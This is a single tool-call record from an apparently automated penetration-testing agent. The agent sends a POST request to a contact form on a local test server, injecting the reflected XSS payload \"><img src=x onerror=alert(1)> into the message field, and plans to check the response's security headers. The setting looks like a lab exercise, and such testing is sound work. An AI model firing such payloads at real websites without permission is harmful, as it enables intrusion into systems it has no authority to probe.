# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试img标签onerror事件XSS Payload并检查响应头安全策略

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"\u003cimg","method":"POST","post-params":"name=test\u0026email=test@test.com\u0026message=\\\"\u003e\u003cimg src=x onerror=alert(1)\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/contact.php"},"human_readable_thought":"测试img标签onerror事件XSS Payload并检查响应头安全策略","identifier":"contact_xss_img_onerror","next_movements":[]}
```

